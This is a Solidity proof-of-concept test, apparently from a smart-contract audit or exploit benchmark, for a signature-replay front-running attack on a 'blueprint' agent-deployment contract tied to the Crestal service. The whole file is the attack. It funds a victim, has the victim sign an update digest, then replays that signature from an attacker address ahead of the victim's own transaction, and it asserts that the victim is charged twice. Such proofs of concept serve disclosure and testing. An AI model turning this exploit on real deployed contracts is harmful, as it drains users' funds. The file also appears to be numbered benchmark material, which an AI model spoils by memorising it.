// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_391_L01_r1 is ExhibitHarness {
    uint256 private constant VICTIM_PK = 0xA11CE;
    address private victim;
    address private attacker;
    bytes32 private proj;
    bytes32 private reqId;

    string private constant CONFIG = "base64config";
    string private constant SERVER = "app.crestal.network";

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        attacker = address(0xB0B);

        _setupAdmin();
        _fundVictim();
        _register();
        _createAgent();

        bytes memory sig = _signUpdate();
        _attackThenVictim(sig);

        assertEq(mockToken.balanceOf(victim), 800e18, "victim should be double charged");
    }

    function _setupAdmin() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundVictim() private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _register() private {
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);
    }

    function _createAgent() private {
        proj = keccak256("exploit-project-391");
        vm.prank(victim);
        reqId = blueprint.createAgentWithToken(
            proj, CONFIG, workerAddress, SERVER, address(mockToken)
        );
    }

    function _signUpdate() private returns (bytes memory sig) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(proj, CONFIG, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function _attackThenVictim(bytes memory sig) private {
        // Attacker front-runs with the copied victim signature.
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), proj, reqId, CONFIG, sig
        );

        // Victim's original transaction lands afterward and is charged again.
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), proj, reqId, CONFIG, sig
        );
    }
}
